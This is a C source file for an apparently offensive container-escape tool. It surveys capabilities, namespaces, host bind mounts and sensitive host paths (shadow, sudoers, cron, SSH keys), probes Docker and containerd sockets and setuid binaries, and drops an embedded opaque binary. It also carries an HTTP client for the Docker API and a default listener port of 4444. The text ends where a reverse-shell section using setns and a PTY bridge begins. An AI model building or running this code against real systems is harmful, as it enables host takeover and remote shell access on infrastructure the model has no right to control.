#define _GNU_SOURCE
#include <arpa/inet.h>
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <netdb.h>
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mount.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/statfs.h>
#include <sys/sysmacros.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <termios.h>
#include <time.h>
#include <unistd.h>

/* Embedded static pcx binary (built from third_party/pcx) */
extern const unsigned char _binary_pcx_blob_bin_start[];
extern const unsigned char _binary_pcx_blob_bin_end[];

#define RESULT_NONE 2
#define CGROUP2_SUPER_MAGIC 0x63677270

static const char *C_RESET = "\033[0m";
static const char *C_RED = "\033[31m";
static const char *C_GREEN = "\033[32m";
static const char *C_YELLOW = "\033[33m";
static const char *C_CYAN = "\033[36m";
static const char *C_BOLD = "\033[1m";

static char g_workdir[PATH_MAX];
static char g_host_workdir[PATH_MAX];
static char g_upperdir[PATH_MAX];
static char g_pcx_path[PATH_MAX];
static char g_result_file[PATH_MAX];
static const char *g_lhost = NULL;
static int g_lport = 4444;

struct mntinfo {
    char root[PATH_MAX];
    char mp[PATH_MAX];
    char fstype[64];
    char opts[512];
    char source[PATH_MAX];
    char superopts[1024];
};

static void init_colors(void)
{
    const char *nc = getenv("NO_COLOR");
    if (nc && *nc) {
        C_RESET = C_RED = C_GREEN = C_YELLOW = C_CYAN = C_BOLD = "";
    }
}

static void say(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
}

static void die(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fprintf(stderr, "[-] ");
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fprintf(stderr, "\n");
    exit(1);
}

static int copy_str(char *dst, size_t n, const char *src)
{
    if (n == 0) return 0;
    snprintf(dst, n, "%s", src ? src : "");
    return 0;
}

static int write_all_fd(int fd, const void *buf, size_t len)
{
    const char *p = buf;
    while (len > 0) {
        ssize_t w = write(fd, p, len);
        if (w < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        p += w;
        len -= (size_t)w;
    }
    return 0;
}

static int read_file(const char *path, char *buf, size_t bufsz)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    size_t off = 0;
    while (off + 1 < bufsz) {
        ssize_t r = read(fd, buf + off, bufsz - off - 1);
        if (r < 0) {
            if (errno == EINTR) continue;
            close(fd);
            return -1;
        }
        if (r == 0) break;
        off += (size_t)r;
    }
    buf[off] = '\0';
    close(fd);
    return (int)off;
}

static char *slurp_file(const char *path, size_t *len_out)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return NULL;
    struct stat st;
    if (fstat(fd, &st) < 0) { close(fd); return NULL; }
    size_t cap = (size_t)st.st_size + 1;
    if (cap < 4096) cap = 4096;
    char *buf = malloc(cap);
    if (!buf) { close(fd); return NULL; }
    size_t off = 0;
    for (;;) {
        if (off + 1 >= cap) {
            cap *= 2;
            char *nb = realloc(buf, cap);
            if (!nb) { free(buf); close(fd); return NULL; }
            buf = nb;
        }
        ssize_t r = read(fd, buf + off, cap - off - 1);
        if (r < 0) {
            if (errno == EINTR) continue;
            free(buf); close(fd); return NULL;
        }
        if (r == 0) break;
        off += (size_t)r;
    }
    buf[off] = '\0';
    close(fd);
    if (len_out) *len_out = off;
    return buf;
}

static int write_file_mode(const char *path, const void *data, size_t len, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) return -1;
    int rc = write_all_fd(fd, data, len);
    if (rc == 0) (void)fchmod(fd, mode);
    close(fd);
    return rc;
}

static int mkdir_p(const char *path, mode_t mode)
{
    char tmp[PATH_MAX];
    copy_str(tmp, sizeof(tmp), path);
    size_t len = strlen(tmp);
    while (len > 1 && tmp[len - 1] == '/') tmp[--len] = '\0';
    for (char *p = tmp + 1; *p; p++) {
        if (*p == '/') {
            *p = '\0';
            if (mkdir(tmp, mode) < 0 && errno != EEXIST) return -1;
            *p = '/';
        }
    }
    if (mkdir(tmp, mode) < 0 && errno != EEXIST) return -1;
    return 0;
}

static int file_exists(const char *path)
{
    struct stat st;
    return stat(path, &st) == 0;
}

static int copy_file(const char *src, const char *dst, mode_t mode)
{
    int in = open(src, O_RDONLY);
    if (in < 0) return -1;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (out < 0) { close(in); return -1; }
    char buf[65536];
    int rc = 0;
    for (;;) {
        ssize_t r = read(in, buf, sizeof(buf));
        if (r < 0) {
            if (errno == EINTR) continue;
            rc = -1; break;
        }
        if (r == 0) break;
        if (write_all_fd(out, buf, (size_t)r) < 0) { rc = -1; break; }
    }
    close(in);
    if (rc == 0) (void)fchmod(out, mode);
    close(out);
    return rc;
}

static int copy_self(const char *dst)
{
    if (copy_file("/proc/self/exe", dst, 0755) < 0) return -1;
    chmod(dst, 0755);
    return 0;
}

static int run_wait(char *const argv[])
{
    pid_t p = fork();
    if (p < 0) return -1;
    if (p == 0) {
        execvp(argv[0], argv);
        _exit(127);
    }
    int st = 0;
    while (waitpid(p, &st, 0) < 0) {
        if (errno != EINTR) return -1;
    }
    if (WIFEXITED(st)) return WEXITSTATUS(st);
    if (WIFSIGNALED(st)) return 128 + WTERMSIG(st);
    return -1;
}

static int run_capture(char *const argv[], char *out, size_t outsz)
{
    int pfd[2];
    if (pipe(pfd) < 0) return -1;
    pid_t p = fork();
    if (p < 0) { close(pfd[0]); close(pfd[1]); return -1; }
    if (p == 0) {
        close(pfd[0]);
        dup2(pfd[1], 1);
        dup2(pfd[1], 2);
        close(pfd[1]);
        execvp(argv[0], argv);
        _exit(127);
    }
    close(pfd[1]);
    size_t off = 0;
    if (out && outsz) {
        for (;;) {
            ssize_t r = read(pfd[0], out + off, outsz - off - 1);
            if (r < 0) {
                if (errno == EINTR) continue;
                break;
            }
            if (r == 0) break;
            off += (size_t)r;
            if (off + 1 >= outsz) break;
        }
        out[off] = '\0';
    } else {
        char tmp[256];
        while (read(pfd[0], tmp, sizeof(tmp)) > 0) {}
    }
    close(pfd[0]);
    int st = 0;
    while (waitpid(p, &st, 0) < 0) {
        if (errno != EINTR) break;
    }
    if (WIFEXITED(st)) return WEXITSTATUS(st);
    return -1;
}

static void find_upperdir(void)
{
    if (g_upperdir[0]) return;
    FILE *f = fopen("/proc/self/mountinfo", "r");
    if (!f) return;
    char *line = NULL;
    size_t cap = 0;
    while (getline(&line, &cap, f) >= 0) {
        char *dash = strstr(line, " - ");
        if (!dash) continue;
        char *up = strstr(dash, "upperdir=");
        if (!up) continue;
        up += strlen("upperdir=");
        char *end = up;
        while (*end && *end != ',' && *end != ' ' && *end != '\n') end++;
        size_t n = (size_t)(end - up);
        if (n > 0 && n < sizeof(g_upperdir)) {
            memcpy(g_upperdir, up, n);
            g_upperdir[n] = '\0';
            break;
        }
    }
    free(line);
    fclose(f);
}

/*
 * Choose a private work directory. If need_host is set, the directory must
 * reside on the container root filesystem (overlay upperdir) so that its host
 * path can be derived and bind-mounted/executed from the host side.
 */
static int ensure_workdir(int need_host)
{
    find_upperdir();
    if (g_workdir[0]) {
        if (!need_host || (g_host_workdir[0])) return 0;
    }
    const char *bases[] = { "/tmp", "/var/tmp", "/", NULL };
    struct stat rootst;
    int have_root = stat("/", &rootst) == 0;
    for (int i = 0; bases[i]; i++) {
        char dir[PATH_MAX];
        snprintf(dir, sizeof(dir), "%s/.ngwnflag_%u", bases[i], (unsigned)geteuid());
        if (mkdir(dir, 0700) < 0 && errno != EEXIST) continue;
        struct stat ds;
        if (stat(dir, &ds) < 0 || !S_ISDIR(ds.st_mode)) continue;
        if (ds.st_uid != geteuid() && geteuid() != 0) continue;
        if (access(dir, W_OK | X_OK) != 0) continue;
        if (need_host) {
            if (!g_upperdir[0] || !have_root) continue;
            if (ds.st_dev != rootst.st_dev) continue;
        }
        copy_str(g_workdir, sizeof(g_workdir), dir);
        if (need_host) {
            char rel[PATH_MAX];
            copy_str(rel, sizeof(rel), dir);
            /* host path = upperdir + container absolute path */
            snprintf(g_host_workdir, sizeof(g_host_workdir), "%s%s",
                     g_upperdir, rel);
        }
        return 0;
    }
    return -1;
}

static const char *get_pcx_path(void)
{
    if (g_pcx_path[0]) return g_pcx_path;
    if (ensure_workdir(0) < 0) return NULL;
    snprintf(g_pcx_path, sizeof(g_pcx_path), "%s/pcx", g_workdir);
    size_t embed_len = (size_t)(_binary_pcx_blob_bin_end - _binary_pcx_blob_bin_start);
    struct stat st;
    if (stat(g_pcx_path, &st) == 0 && (size_t)st.st_size == embed_len &&
        access(g_pcx_path, X_OK) == 0)
        return g_pcx_path;
    if (write_file_mode(g_pcx_path, _binary_pcx_blob_bin_start, embed_len, 0755) < 0)
        return NULL;
    return g_pcx_path;
}

static int pcx_run(const char *arg1, const char *arg2, const char *arg3,
                   const char *arg4, const char *arg5, const char *arg6,
                   const char *arg7, const char *arg8, const char *arg9,
                   const char *arg10)
{
    const char *pcx = get_pcx_path();
    if (!pcx) {
        say("[-] 无法释放内嵌 pcx\n");
        return 1;
    }
    const char *av[24];
    int n = 0;
    av[n++] = pcx;
    const char *args[12] = { arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10, NULL };
    for (int i = 0; i < 10 && args[i]; i++) av[n++] = args[i];
    av[n] = NULL;
    return run_wait((char *const *)av);
}

static void mark_result(int ok)
{
    if (!g_result_file[0]) return;
    write_file_mode(g_result_file, ok ? "1\n" : "0\n", 2, 0666);
}

/* ------------------------------------------------------------------ */
/* recon                                                               */
/* ------------------------------------------------------------------ */

static int parse_cap_value(const char *status, const char *key, unsigned long long *out)
{
    char pat[64];
    snprintf(pat, sizeof(pat), "\n%s", key);
    const char *p = strstr(status, pat);
    if (!p) {
        if (strncmp(status, key, strlen(key)) == 0) p = status - 1; else return -1;
    }
    p += 1 + strlen(key);
    while (*p == ' ' || *p == '\t' || *p == ':') p++;
    char *end = NULL;
    unsigned long long v = strtoull(p, &end, 16);
    if (end == p) return -1;
    *out = v;
    return 0;
}

static int cap_set(unsigned long long mask, int cap)
{
    return (mask >> cap) & 1ULL;
}

static int pseudo_fstype(const char *fs)
{
    static const char *list[] = {
        "proc", "sysfs", "tmpfs", "devtmpfs", "devpts", "cgroup", "cgroup2",
        "mqueue", "securityfs", "debugfs", "tracefs", "pstore", "bpf", "autofs",
        "configfs", "fusectl", "hugetlbfs", "ramfs", "nsfs", "rpc_pipefs",
        "overlay", "squashfs", "iso9660", "efivarfs", "binfmt_misc", "selinuxfs",
        NULL
    };
    for (int i = 0; list[i]; i++)
        if (strcmp(fs, list[i]) == 0) return 1;
    return 0;
}

static int parse_mountinfo(struct mntinfo *arr, int max)
{
    FILE *f = fopen("/proc/self/mountinfo", "r");
    if (!f) return 0;
    char *line = NULL;
    size_t cap = 0;
    int n = 0;
    while (n < max && getline(&line, &cap, f) >= 0) {
        char *save = NULL;
        char *tok = strtok_r(line, " ", &save);
        int idx = 0;
        struct mntinfo m;
        memset(&m, 0, sizeof(m));
        int after_dash = 0;
        while (tok) {
            if (!after_dash) {
                if (strcmp(tok, "-") == 0) {
                    after_dash = 1;
                } else if (idx == 3) {
                    copy_str(m.root, sizeof(m.root), tok);
                } else if (idx == 4) {
                    copy_str(m.mp, sizeof(m.mp), tok);
                } else if (idx == 5) {
                    copy_str(m.opts, sizeof(m.opts), tok);
                }
                idx++;
            } else {
                if (m.fstype[0] == '\0') copy_str(m.fstype, sizeof(m.fstype), tok);
                else if (m.source[0] == '\0') copy_str(m.source, sizeof(m.source), tok);
                else {
                    if (m.superopts[0]) {
                        size_t l = strlen(m.superopts);
                        snprintf(m.superopts + l, sizeof(m.superopts) - l, " %s", tok);
                    } else {
                        copy_str(m.superopts, sizeof(m.superopts), tok);
                    }
                }
            }
            tok = strtok_r(NULL, " ", &save);
        }
        if (m.mp[0] && m.fstype[0]) arr[n++] = m;
    }
    free(line);
    fclose(f);
    return n;
}

static int is_ro_opts(const char *opts)
{
    if (!opts) return 0;
    if (strncmp(opts, "ro,", 3) == 0 || strcmp(opts, "ro") == 0) return 1;
    if (strstr(opts, ",ro,") || (strlen(opts) >= 3 && strcmp(opts + strlen(opts) - 3, ",ro") == 0))
        return 1;
    return 0;
}

static int sensitive_host_path(const char *p)
{
    static const char *keys[] = {
        "/etc/cron", "/var/spool/cron", "/etc/crontab", "/etc/sudoers",
        "/etc/ld.so.preload", "/etc/passwd", "/etc/shadow", "/.ssh",
        "authorized_keys", "/root/", "/etc/systemd/system", "/etc/rc.local",
        "/etc/profile.d", "/etc/bash.bashrc", "/etc/init.d", "/etc/ssh",
        "/etc/nginx", "/var/www", "/opt/", NULL
    };
    for (int i = 0; keys[i]; i++)
        if (strstr(p, keys[i])) return 1;
    return 0;
}

static int check_unix_socket(const char *path, const char *label)
{
    struct stat st;
    if (stat(path, &st) < 0 || !S_ISSOCK(st.st_mode)) return 0;
    say("  [SOCK] %-40s %s (%s, %o)\n", path, label, S_ISSOCK(st.st_mode) ? "socket" : "?",
        st.st_mode & 0777);
    return 1;
}

static void cmd_recon(int argc, char **argv)
{
    (void)argc; (void)argv;
    struct utsname uts;
    uname(&uts);
    char host[256] = "?";
    gethostname(host, sizeof(host) - 1);
    char osrel[512] = "";
    if (read_file("/etc/os-release", osrel, sizeof(osrel)) > 0) {
        char *p = strstr(osrel, "PRETTY_NAME=");
        if (p) {
            p += strlen("PRETTY_NAME=");
            if (*p == '"') p++;
            char *e = strchr(p, '"');
            if (!e) e = strchr(p, '\n');
            if (e) *e = '\0';
            memmove(osrel, p, strlen(p) + 1);
        } else copy_str(osrel, sizeof(osrel), "unknown");
    } else copy_str(osrel, sizeof(osrel), "unknown");

    say("%s[*] 环境侦察%s\n", C_BOLD, C_RESET);
    say("  hostname       : %s\n", host);
    say("  uid/gid        : %u/%u (euid=%u)\n", (unsigned)getuid(), (unsigned)getgid(),
        (unsigned)geteuid());
    say("  kernel         : %s %s %s\n", uts.sysname, uts.release, uts.machine);
    say("  os             : %s\n", osrel);

    int container = 0;
    if (file_exists("/.dockerenv")) container = 1;
    if (file_exists("/run/.containerenv")) container = 1;
    if (getenv("KUBERNETES_SERVICE_HOST")) container = 1;
    char cg[512] = "";
    if (read_file("/proc/self/cgroup", cg, sizeof(cg)) > 0 &&
        (strstr(cg, "docker") || strstr(cg, "kubepods") || strstr(cg, "containerd") ||
         strstr(cg, "lxc") || strstr(cg, "libpod")))
        container = 1;
    const char *cgenv = getenv("container");
    if (cgenv && *cgenv) container = 1;
    say("  container      : %s\n", container ? "yes" : "not detected");
    if (getenv("KUBERNETES_SERVICE_HOST"))
        say("  kubernetes     : pod (KUBERNETES_SERVICE_HOST=%s)\n",
            getenv("KUBERNETES_SERVICE_HOST"));

    char status[8192] = "";
    unsigned long long capeff = 0, capprm = 0, capbnd = 0, sec = 0, nonnp = 0;
    if (read_file("/proc/self/status", status, sizeof(status)) > 0) {
        parse_cap_value(status, "CapEff:", &capeff);
        parse_cap_value(status, "CapPrm:", &capprm);
        parse_cap_value(status, "CapBnd:", &capbnd);
        parse_cap_value(status, "Seccomp:", &sec);
        parse_cap_value(status, "NoNewPrivs:", &nonnp);
    }
    say("  CapEff         : %016llx  CapPrm=%016llx  CapBnd=%016llx\n",
        capeff, capprm, capbnd);
    say("  interesting    :%s%s%s%s%s%s%s%s\n",
        cap_set(capeff, 21) ? " CAP_SYS_ADMIN" : "",
        cap_set(capeff, 19) ? " CAP_SYS_PTRACE" : "",
        cap_set(capeff, 2) ? " CAP_DAC_READ_SEARCH" : "",
        cap_set(capeff, 1) ? " CAP_DAC_OVERRIDE" : "",
        cap_set(capeff, 0) ? " CAP_CHOWN" : "",
        cap_set(capeff, 12) ? " CAP_NET_ADMIN" : "",
        cap_set(capeff, 16) ? " CAP_SYS_MODULE" : "",
        cap_set(capeff, 17) ? " CAP_SYS_RAWIO" : "");
    say("  seccomp        : %llu  NoNewPrivs=%llu\n", sec, nonnp);

    int cgroup2 = 0;
    struct statfs sfs;
    if (statfs("/sys/fs/cgroup", &sfs) == 0 && (unsigned long)sfs.f_type == CGROUP2_SUPER_MAGIC)
        cgroup2 = 1;
    else if (file_exists("/sys/fs/cgroup/cgroup.controllers")) cgroup2 = 1;
    say("  cgroup         : %s\n", cgroup2 ? "v2 (release_agent unavailable)" : "v1/hybrid");

    const char *nsnames[] = { "pid", "mnt", "net", "ipc", "uts", "user", NULL };
    say("  namespaces     :\n");
    for (int i = 0; nsnames[i]; i++) {
        char p1[128], p2[128], l1[128] = "?", l2[128] = "?";
        snprintf(p1, sizeof(p1), "/proc/self/ns/%s", nsnames[i]);
        snprintf(p2, sizeof(p2), "/proc/1/ns/%s", nsnames[i]);
        ssize_t n1 = readlink(p1, l1, sizeof(l1) - 1);
        ssize_t n2 = readlink(p2, l2, sizeof(l2) - 1);
        if (n1 > 0) l1[n1] = '\0';
        if (n2 > 0) l2[n2] = '\0';
        say("    %-5s : self=%s pid1=%s %s\n", nsnames[i], l1, l2,
            strcmp(l1, l2) == 0 ? "(same)" : "(different)");
    }
    char comm1[128] = "?";
    if (read_file("/proc/1/comm", comm1, sizeof(comm1)) > 0) {
        char *nl = strchr(comm1, '\n');
        if (nl) *nl = '\0';
    }
    say("  pid 1 comm     : %s\n", comm1);

    struct stat st_root, st_p1;
    if (stat("/", &st_root) == 0 && stat("/proc/1/root", &st_p1) == 0)
        say("  pid1 root      : %s\n", (st_root.st_dev != st_p1.st_dev ||
                                      st_root.st_ino != st_p1.st_ino) ?
            "different filesystem (possible host root)" : "same as current root");

    say("\n%s[*] 挂载点（宿主 bind / 敏感路径）%s\n", C_BOLD, C_RESET);
    struct mntinfo mnts[256];
    int nm = parse_mountinfo(mnts, 256);
    int shown_bind = 0;
    for (int i = 0; i < nm; i++) {
        struct mntinfo *m = &mnts[i];
        if (pseudo_fstype(m->fstype)) continue;
        if (m->root[0] != '/') continue;
        if (strcmp(m->mp, "/") == 0) continue;
        int bind = (strcmp(m->root, "/") != 0) || (strcmp(m->fstype, "overlay") != 0);
        if (!bind) continue;
        int root_bind = (strcmp(m->root, "/") == 0);
        char etcprobe[PATH_MAX + 32], binprobe[PATH_MAX + 32];
        snprintf(etcprobe, sizeof(etcprobe), "%s/etc", m->mp);
        snprintf(binprobe, sizeof(binprobe), "%s/bin", m->mp);
        int looks_hostroot = root_bind && file_exists(etcprobe) && file_exists(binprobe);
        const char *tag = looks_hostroot ? "[HOST-ROOT?]"
                        : sensitive_host_path(m->root) ? "[HOST-BIND!]"
                        : sensitive_host_path(m->mp) ? "[HOST-BIND?]" : "[bind]";
        say("  %-12s host_root=%-45s -> mp=%s (%s)\n", tag, m->root, m->mp,
            is_ro_opts(m->opts) ? "ro" : "rw");
        shown_bind++;
        if (looks_hostroot)
            say("                 ^^^ 可能是宿主机根文件系统挂载\n");
    }
    if (!shown_bind) say("  (未发现明显的宿主 bind mount)\n");
    if (g_upperdir[0]) say("  overlay upper  : %s\n", g_upperdir);

    say("\n%s[*] 运行时套接字 / API%s\n", C_BOLD, C_RESET);
    const char *dockerenv = getenv("DOCKER_HOST");
    if (dockerenv && *dockerenv) say("  DOCKER_HOST    : %s\n", dockerenv);
    check_unix_socket("/var/run/docker.sock", "Docker API");
    check_unix_socket("/run/docker.sock", "Docker API");
    check_unix_socket("/run/containerd/containerd.sock", "containerd");
    check_unix_socket("/var/run/containerd/containerd.sock", "containerd");
    check_unix_socket("/run/podman/podman.sock", "podman");

    say("\n%s[*] 本地提权 / 页缓存写%s\n", C_BOLD, C_RESET);
    const char *suid[] = { "/bin/su", "/usr/bin/su", "/bin/passwd", "/usr/bin/passwd",
                           "/usr/bin/sudo", "/bin/mount", "/usr/bin/newgrp", NULL };
    int suid_cnt = 0;
    for (int i = 0; suid[i]; i++) {
        struct stat s;
        if (stat(suid[i], &s) == 0 && s.st_uid == 0 && (s.st_mode & S_ISUID)) {
            say("  setuid-root    : %s\n", suid[i]);
            suid_cnt++;
        }
    }
    if (!suid_cnt) say("  setuid-root    : (常见路径未找到)\n");

    const char *pcx = get_pcx_path();
    if (pcx) {
        say("  pcx backend    :\n");
        const char *av[] = { pcx, "probe", NULL };
        int rc = run_wait((char *const *)av);
        if (rc != 0) say("  (pcx probe 失败，退出码 %d)\n", rc);
    } else {
        say("  pcx            : 释放失败\n");
    }
}

/* ------------------------------------------------------------------ */
/* HTTP client over unix socket / tcp                                  */
/* ------------------------------------------------------------------ */

struct http_resp {
    int status;
    char *body;
    size_t len;
};

static int connect_tcp(const char *hostport)
{
    char host[256], port[16];
    const char *colon;
    if (hostport[0] == '[') {
        const char *rb = strchr(hostport, ']');
        if (!rb || rb[1] != ':') return -1;
        size_t hl = (size_t)(rb - (hostport + 1));
        if (hl >= sizeof(host)) return -1;
        memcpy(host, hostport + 1, hl);
        host[hl] = '\0';
        copy_str(port, sizeof(port), rb + 2);
    } else {
        colon = strrchr(hostport, ':');
        if (!colon) return -1;
        size_t hl = (size_t)(colon - hostport);
        if (hl >= sizeof(host)) return -1;
        memcpy(host, hostport, hl);
        host[hl] = '\0';
        copy_str(port, sizeof(port), colon + 1);
    }
    if (strcmp(host, "localhost") == 0) copy_str(host, sizeof(host), "127.0.0.1");
    int pnum = atoi(port);
    if (pnum <= 0 || pnum > 65535) return -1;

    struct sockaddr_in sa4;
    struct sockaddr_in6 sa6;
    struct sockaddr *sa = NULL;
    socklen_t salen = 0;
    int family = AF_UNSPEC;
    memset(&sa4, 0, sizeof(sa4));
    memset(&sa6, 0, sizeof(sa6));
    if (inet_pton(AF_INET, host, &sa4.sin_addr) == 1) {
        sa4.sin_family = AF_INET;
        sa4.sin_port = htons((uint16_t)pnum);
        sa = (struct sockaddr *)&sa4;
        salen = sizeof(sa4);
        family = AF_INET;
    } else if (inet_pton(AF_INET6, host, &sa6.sin6_addr) == 1) {
        sa6.sin6_family = AF_INET6;
        sa6.sin6_port = htons((uint16_t)pnum);
        sa = (struct sockaddr *)&sa6;
        salen = sizeof(sa6);
        family = AF_INET6;
    } else {
        return -1;
    }
    int fd = socket(family, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    struct timeval tv = { 8, 0 };
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    if (connect(fd, sa, salen) < 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static int connect_unix(const char *path)
{
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    if (strlen(path) >= sizeof(sa.sun_path)) { close(fd); return -1; }
    copy_str(sa.sun_path, sizeof(sa.sun_path), path);
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        close(fd);
        return -1;
    }
    return fd;
}

static int connect_endpoint(const char *endpoint)
{
    if (strncmp(endpoint, "unix:", 5) == 0) return connect_unix(endpoint + 5);
    if (strncmp(endpoint, "tcp:", 4) == 0) return connect_tcp(endpoint + 4);
    return -1;
}

static char *decode_chunked(const char *in, size_t inlen, size_t *outlen)
{
    size_t cap = inlen + 1;
    char *out = malloc(cap);
    if (!out) return NULL;
    size_t o = 0;
    const char *p = in;
    const char *end = in + inlen;
    while (p < end) {
        const char *crlf = memmem(p, (size_t)(end - p), "\r\n", 2);
        if (!crlf) break;
        char szbuf[32];
        size_t sl = (size_t)(crlf - p);
        if (sl >= sizeof(szbuf)) break;
        memcpy(szbuf, p, sl);
        szbuf[sl] = '\0';
        char *semi = strchr(szbuf, ';');
        if (semi) *semi = '\0';
        unsigned long sz = strtoul(szbuf, NULL, 16);
        p = crlf + 2;
        if (sz == 0) break;
        if (p + sz > end) sz = (unsigned long)(end - p);
        if (o + sz + 1 >= cap) {
            cap = (o + sz + 1) * 2;
            char *nb = realloc(out, cap);
            if (!nb) { free(out); return NULL; }
            out = nb;
        }
        memcpy(out + o, p, sz);
        o += sz;
        p += sz;
        if (p + 2 <= end && p[0] == '\r' && p[1] == '\n') p += 2;
    }
    out[o] = '\0';
    *outlen = o;
    return out;
}

static int http_do(const char *endpoint, const char *method, const char *path,
                   const char *body, struct http_resp *resp)
{
    memset(resp, 0, sizeof(*resp));
    int fd = connect_endpoint(endpoint);
    if (fd < 0) return -1;
    struct timeval tv = { 8, 0 };
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

    size_t blen = body ? strlen(body) : 0;
    size_t hcap = strlen(method) + strlen(path) + 512;
    char *req = malloc(hcap);
    if (!req) { close(fd); return -1; }
    int hl = snprintf(req, hcap,
        "%s %s HTTP/1.1\r\n"
        "Host: docker\r\n"
        "User-Agent: ngwnflag\r\n"
        "Accept: application/json\r\n"
        "Content-Type: application/json\r\n"
        "Content-Length: %zu\r\n"
        "Connection: close\r\n\r\n",
        method, path, blen);
    if (write_all_fd(fd, req, (size_t)hl) < 0 ||
        (blen > 0 && write_all_fd(fd, body, blen) < 0)) {
        free(req); close(fd); return -1;
    }
    free(req);

    size_t cap = 8192, off = 0;
    char *buf = malloc(cap);
    if (!buf) { close(fd); return -1; }
    for (;;) {
        if (off + 4096 >= cap) {
            cap *= 2;
            char *nb = realloc(buf, cap);
            if (!nb) { free(buf); close(fd); return -1; }
            buf = nb;
        }
        ssize_t r = read(fd, buf + off, cap - off - 1);
        if (r < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (r == 0) break;
        off += (size_t)r;
    }
    close(fd);
    buf[off] = '\0';

    char *hdr_end = memmem(buf, off, "\r\n\r\n", 4);
    if (!hdr_end) { free(buf); return -1; }
    size_t hdr_len = (size_t)(hdr_end - buf);
    char *hdr = malloc(hdr_len + 1);
    if (!hdr) { free(buf); return -1; }
    memcpy(hdr, buf, hdr_len);
    hdr[hdr_len] = '\0';

    char *sp = strchr(hdr, ' ');
    int status = sp ? atoi(sp + 1) : 0;
    resp->status = status;

    char *bstart = hdr_end + 4;
    size_t brawlen = off - (size_t)(bstart - buf);
    int chunked = strcasestr(hdr, "Transfer-Encoding:") &&
                  strcasestr(hdr, "chunked") != NULL;
    if (chunked) {
        resp->body = decode_chunked(bstart, brawlen, &resp->len);
    } else {
        resp->body = malloc(brawlen + 1);
        if (resp->body) {
            memcpy(resp->body, bstart, brawlen);
            resp->body[brawlen] = '\0';
            resp->len = brawlen;
        }
    }
    free(hdr);
    free(buf);
    if (!resp->body) return -1;
    return 0;
}

static void http_free(struct http_resp *r)
{
    free(r->body);
    r->body = NULL;
}

static char *json_escape(const char *s)
{
    size_t n = strlen(s);
    char *out = malloc(n * 2 + 8);
    if (!out) return NULL;
    size_t o = 0;
    for (size_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)s[i];
        switch (c) {
        case '"': out[o++] = '\\'; out[o++] = '"'; break;
        case '\\': out[o++] = '\\'; out[o++] = '\\'; break;
        case '\n': out[o++] = '\\'; out[o++] = 'n'; break;
        case '\r': out[o++] = '\\'; out[o++] = 'r'; break;
        case '\t': out[o++] = '\\'; out[o++] = 't'; break;
        default:
            if (c < 0x20) {
                o += (size_t)snprintf(out + o, 8, "\\u%04x", c);
            } else out[o++] = (char)c;
        }
    }
    out[o] = '\0';
    return out;
}

static int json_get_string(const char *json, const char *key, char *out, size_t outsz)
{
    char pat[128];
    snprintf(pat, sizeof(pat), "\"%s\"", key);
    const char *p = strstr(json, pat);
    if (!p) return -1;
    p += strlen(pat);
    while (*p == ' ' || *p == '\t' || *p == '\r' || *p == '\n' || *p == ':') p++;
    if (*p != '"') return -1;
    p++;
    size_t o = 0;
    while (*p && *p != '"' && o + 1 < outsz) {
        if (*p == '\\' && p[1]) {
            p++;
            switch (*p) {
            case 'n': out[o++] = '\n'; break;
            case 'r': out[o++] = '\r'; break;
            case 't': out[o++] = '\t'; break;
            default: out[o++] = *p; break;
            }
            p++;
        } else {
            out[o++] = *p++;
        }
    }
    out[o] = '\0';
    return 0;
}

static int collect_image_ids(const char *json, char ids[][160], int max)
{
    int count = 0;
    const char *p = json;
    while (count < max) {
        const char *q = strstr(p, "\"Id\"");
        if (!q) break;
        const char *colon = strchr(q + 4, ':');
        if (!colon) break;
        const char *v = colon + 1;
        while (*v == ' ' || *v == '\t' || *v == '\r' || *v == '\n') v++;
        if (*v != '"') { p = q + 4; continue; }
        v++;
        const char *e = strchr(v, '"');
        if (!e) break;
        size_t l = (size_t)(e - v);
        if (l > 0 && l < 159) {
            char tmp[160];
            memcpy(tmp, v, l);
            tmp[l] = '\0';
            int dup = 0;
            for (int i = 0; i < count; i++)
                if (strcmp(ids[i], tmp) == 0) dup = 1;
            if (!dup) copy_str(ids[count++], 160, tmp);
        }
        p = e + 1;
    }
    return count;
}

/* ------------------------------------------------------------------ */
/* reverse shell                                                       */
/* ------------------------------------------------------------------ */

static int try_setns_file(const char *path, int nstype)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    int rc = setns(fd, nstype);
    close(fd);
    return rc;
}

static void reap_child(pid_t pid)
{
    for (int i = 0; i < 20; i++) {
        int st = 0;
        pid_t r = waitpid(pid, &st, WNOHANG);
        if (r == pid || r < 0) return;
        usleep(10000);
    }
    kill(pid, SIGKILL);
    waitpid(pid, NULL, 0);
}

/* Bridge the reverse-shell socket to a real PTY so the remote shell gets
 * line editing, echo, job control and Ctrl-C. Returns 0 if handled. */
